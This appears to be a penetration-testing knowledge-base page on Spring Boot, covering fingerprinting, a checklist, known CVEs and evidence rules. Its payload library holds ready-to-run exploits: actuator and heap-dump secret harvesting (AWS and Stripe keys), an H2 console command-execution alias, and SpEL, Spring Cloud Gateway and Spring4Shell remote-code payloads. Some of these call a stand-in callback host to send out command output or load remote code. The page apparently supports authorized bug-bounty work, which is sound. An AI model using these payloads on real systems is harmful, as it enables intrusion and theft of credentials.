# Spring Boot — tech-stack vuln knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting.

## Fingerprinting

**Strong indicators:**
- Header `X-Application-Context: application`
- `/actuator/health` body contains `"status":"UP"`
- `/actuator/env` returns JSON with `propertySources`
- `Whitelabel Error Page` + `This application has no explicit mapping for /error`
- `JSESSIONID` cookie + any actuator path reachable

**Weak/noisy alone:** generic `/health`/`/info` without the Spring JSON shape, `Server: Apache-Coyote` alone (shared with plain Tomcat), bare `/api`.

## Testing Checklist

1. Probe `/actuator` and `/actuator/health` for the Spring JSON shape (HAL `_links` on Boot 1.x, flat JSON on 2.x/3.x).
2. Enumerate every actuator sub-endpoint (list below) — require actuator-shaped JSON content-type, not just a 200, before calling an endpoint "exposed" (Spring returns 200 Whitelabel/login HTML for many non-actuator paths too).
3. If `/actuator/env` is writable (POST accepted) and `/actuator/refresh` exists, chain env-poisoning → refresh for RCE (logback JNDI, Eureka XStream deserialization).
4. Test for SpEL injection in any field that looks like it's rendered through `@Value` or an email/template engine.
5. Check `/h2-console` for an exposed in-memory DB admin UI (default creds `sa`/empty).
6. Check Spring Cloud Gateway actuator (`/actuator/gateway/routes`) if present — route-filter SpEL injection (CVE-2022-22947).
7. Fingerprint Spring Framework version for Spring4Shell applicability (CVE-2022-22965: < 5.3.18 / < 5.2.20, requires JDK 9+ and WAR-on-Tomcat).

## Technique / Payload Library

**Actuator enumeration (require JSON content-type, not just 200):**
```bash
BASE="https://$TARGET/actuator"
ENDPOINTS=("env" "heapdump" "threaddump" "mappings" "beans" "metrics" "loggers" "info" "health"
           "configprops" "shutdown" "trace" "httptrace" "auditevents" "sessions" "scheduledtasks"
           "caches" "flyway" "liquibase" "refresh" "restart")
for EP in "${ENDPOINTS[@]}"; do
  CT=$(curl -s -o /dev/null -w "%{content_type}" -H "Accept: application/json" "$BASE/$EP")
  BODY=$(curl -s -H "Accept: application/json" "$BASE/$EP")
  echo "$CT" | grep -qi json && ! echo "$BODY" | grep -qi "Whitelabel Error Page\|<html" && echo "[+] EXPOSED: $BASE/$EP"
done
curl -s "$BASE/env" | python3 -m json.tool 2>/dev/null | grep -i "password\|secret\|key\|token\|credential"
curl -s "$BASE/mappings" | python3 -m json.tool 2>/dev/null | grep -oP '"pattern":"\K[^"]+' | sort
```

**Heap dump secret extraction (large file — HEAD first):**
```bash
curl -s "$BASE/heapdump" -o /tmp/heapdump.hprof
strings /tmp/heapdump.hprof | grep -iE "(password|secret|apikey|api_key|token|bearer|private_key)" | sort -u | head -50
strings /tmp/heapdump.hprof | grep -oP "AKIA[A-Z0-9]{16}" | sort -u       # AWS keys
strings /tmp/heapdump.hprof | grep -oP "sk_live_[A-Za-z0-9]+" | sort -u    # Stripe keys
```

**H2 console RCE (if reachable, default `sa`/empty):**
```sql
CREATE ALIAS EXEC AS $$ String exec(String cmd) throws Exception {
  Runtime rt = Runtime.getRuntime();
  String[] commands = {"sh","-c",cmd};
  Process proc = rt.exec(commands);
  return new String(proc.getInputStream().readAllBytes());
} $$;
CALL EXEC('id');
```

**SpEL injection:**
```bash
# Detection: ${7*7} or #{7*7} -> 49 in the response confirms evaluation
curl -s -X POST "https://$TARGET/api/user/name" -H "Content-Type: application/json" -d '{"name": "#{7*7}"}'
# RCE via OOB (exec() returns a Process object, not a string -- nothing reflects; use a callback):
curl -s -X POST "https://$TARGET/api/user/name" -H "Content-Type: application/json" \
  -d '{"name": "#{T(java.lang.Runtime).getRuntime().exec(new String[]{\"sh\",\"-c\",\"curl COLLAB_HOST/spel-$(id|base64)\"})}"}'
# CVE-2022-22963 -- Spring Cloud Function SpEL via header:
curl -s -X POST "https://$TARGET/functionRouter" \
  -H "spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec(\"curl COLLAB_HOST/spel-rce\")" -d "test"
```

**Spring Cloud Gateway actuator SpEL RCE (CVE-2022-22947)** — add a malicious route filter then refresh:
```bash
curl -s -X POST "$BASE/gateway/routes/hax" -H "Content-Type: application/json" \
 -d '{"id":"hax","filters":[{"name":"AddResponseHeader","args":{"name":"X","value":"#{T(java.lang.Runtime).getRuntime().exec(new String[]{ \"id\" })}"}}],"uri":"http://x"}'
curl -s -X POST "$BASE/gateway/refresh"; curl -s "$BASE/gateway/routes"
```

**Writable `/env` → `/refresh` gadget RCE:**
```bash
curl -s -X POST "$BASE/env" -H "Content-Type: application/json" -d '{"name":"logging.config","value":"http://$COLLAB/logback.xml"}'
curl -s -X POST "$BASE/refresh"
```

**Spring4Shell (CVE-2022-22965)** — class-loader data-binding, requires JDK 9+ + WAR-on-Tomcat:
```bash
curl -s "https://$TARGET/api/user" -d "class.module.classLoader.URLs[0]=jar:http://COLLAB_HOST/test.jar!/"
```

**Jolokia JMX exposure:**
```bash
curl -s "https://$TARGET/jolokia/list" | python3 -m json.tool 2>/dev/null | grep -i "type\|operation" | head -30
curl -s "https://$TARGET/jolokia/read/java.lang:type=Runtime/SystemProperties" | python3 -m json.tool | grep -i "password\|secret\|key"
```

## Known CVEs (high-signal sample)

- **CVE-2022-22965** (Spring4Shell) — Spring Framework < 5.3.18 / < 5.2.20 + JDK 9+ + WAR/Tomcat → RCE via class-loader data binding.
- **CVE-2022-22963** — Spring Cloud Function SpEL injection via `spring.cloud.function.routing-expression` header → RCE.
- **CVE-2022-22947** — Spring Cloud Gateway actuator route-filter SpEL injection → RCE (requires actuator write access to `/gateway/routes`).

## Known False-Positive Patterns

- `/health` or `/api/health` that lacks the exact `{"status":"UP"}` JSON shape is probably a custom health check, not Spring Actuator.
- CDN/reverse-proxy caching can make `/actuator/health` return a stale cached 200 — repeated identical timestamps indicate cache, not a live app.
- Generic `/admin` path collisions with WordPress/Drupal are not Spring-specific.
- `/actuator/*` returning a Whitelabel/login HTML page with status 200 is NOT "exposed" — require the actuator JSON content-type as the exposure bar (see enumeration script above).
- Custom apps can imitate the Actuator JSON shape — check for the `X-Application-Context` header or `application/vnd.spring-boot.actuator.v2+json` content-type before concluding genuine Spring Boot.

## Evidence Requirements

- Actuator exposure: raw JSON response with the Content-Type header proving it's the real actuator endpoint, not a generic 200.
- Heapdump: specific strings extracted (redacted in the report) proving real secrets were present, plus file size/HEAD evidence it's a genuine `.hprof`.
- SpEL/Spring4Shell: OOB callback captured with target-specific marker, or `49` arithmetic-evaluation proof plus the full RCE chain demonstrated.

## Related Writeups

- No dedicated Spring Boot writeup found in `writeups/processed/` as of 2026-11-09.

## Sources

- skills2: `hunt-springboot/SKILL.md`, `enriched-security-skills/spring-boot/SKILL.md`
- `hackerone-knowledge/references/report-taxonomy.md`

Cross-refs: `memory/targets/rce.md`, `memory/targets/ssrf.md` (actuator SSRF via gateway), `memory/targets/deserialization.md`.
